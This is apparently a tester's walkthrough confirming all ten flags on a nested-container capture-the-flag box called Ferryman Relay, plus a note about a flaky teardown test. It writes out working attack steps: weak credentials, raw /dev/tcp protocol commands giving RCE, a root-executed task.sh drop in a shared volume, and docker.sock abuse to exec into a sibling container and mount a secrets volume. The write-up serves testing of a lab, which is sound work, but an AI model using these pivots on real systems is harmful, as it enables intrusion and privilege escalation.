# Ferryman Relay — live-platform walkthrough

No box bugs found — all 10 flags confirmed end to end across all 3
nested containers (web, publicly reachable; relay and vault,
internal-only, both only reachable by pivoting through web).

One orchestrator-infra observation, not a box bug (see note at the
bottom): this box's own `tests/test_phase5_legendary.py` intermittently
hits a transient `500` tearing down a *second* instance's privileged
outer dind container via `DELETE /instances/<id>` — `docker rm -f`
occasionally races the nested dockerd's own shutdown. A short retry
clears it every time (confirmed manually: the exact same container ID
that failed once removed cleanly seconds later, already `Exited (137)`).
The real isolation assertions in that test (TLS required, team A's
client cert rejected by team B's daemon) passed both times — only the
`finally:`-block cleanup call was ever affected.

**Flag 1** — HTML comment on `/`.

**Flag 2** — weak creds `relay_ops`/`ferryman2024` at `POST /login`.

**Flags 3-10** all require SSHing in as `relay_ops`/`ferryman2024`
(the published, non-default `-p 22` foothold) and talking to `relay`'s
custom TCP protocol on port 9099 (internal-only, reachable by hostname
from inside web). The real game intends players to reverse-engineer
`relay_client.c` (downloadable from `/downloads/relay-client`) to learn
the wire format; `bash`'s own `/dev/tcp/relay/9099` works just as well
once you know it:
```
MAGIC = FERRY1, pipe-delimited: FERRY1|<CMD>|<token>|<payload>
exec 3<>/dev/tcp/relay/9099; echo 'FERRY1|VERSION' >&3; cat <&3
```
- `FERRY1|VERSION` → flag 3.
- `FERRY1|STATUS|FR-9f2c-RELAY` (token reverse-engineered from the
  client binary) → flag 4.
- `FERRY1|RUN|FR-9f2c-RELAY|<cmd>` → authenticated RCE on **relay**:
  `cat /opt/relay/secret/flag5.txt /opt/relay/secret/relay.conf` →
  flag 5 + the dossier's `emergency_recovery_passphrase`.

**Flags 6/7 — container escape from relay into vault**: relay and
vault share a Docker volume at `/shared`; vault's `poller.sh` executes
anything dropped at `/shared/task.sh` as root, no validation. From the
RUN RCE above:
```
FERRY1|RUN|FR-9f2c-RELAY|echo <base64 of: cat /opt/vault/secret/flag6.txt /opt/vault/secret/flag7.txt> | base64 -d > /shared/task.sh
# wait ~2-3s for poller.sh's loop to pick it up
FERRY1|RUN|FR-9f2c-RELAY|cat /shared/task_output.txt
```
(Base64-wrap the task.sh payload — nesting raw shell syntax through
SSH→protocol-line→remote-shell→task.sh quoting breaks fast otherwise.)

**Flag 8 — sibling-container compromise via vault's docker.sock**:
vault's container has the nested daemon's own `/var/run/docker.sock`
bind-mounted plus the `docker.io` CLI installed, so a task.sh payload
run as vault's root can reach into web directly by its real container
name: `docker exec halcyon-legendary-web cat /opt/web/secret/flag8.txt`
(same task.sh / poll / read-task_output.txt pattern as above). This is
deliberately not readable by `relay_ops` directly — the foothold gets
you in, not root, and the docker-socket pivot is the intended lesson.

**Flag 9 + flag 10** — the `halcyon-legendary-host-secrets` named
volume is never mounted into web/relay/vault directly; the only way in
is spinning up your own throwaway container (again via the
docker.sock pivot) that mounts it:
```
docker run --rm -v halcyon-legendary-host-secrets:/hs alpine sh -c 'cat /hs/flag9.txt; base64 /hs/dossier.enc'
```
gives flag 9 directly and the dossier ciphertext as base64 (pull it
out through the same task_output.txt channel). Decrypt locally with
the dossier passphrase from flag 5's `relay.conf` using the box's own
`flagcrypto.py` scheme (scrypt + AES-256-GCM, `HLCX1` magic + 16-byte
salt + 12-byte nonce + ciphertext||tag) to get flag 10.

All 10 values cross-checked against the platform's HMAC formula —
exact match for every flag.
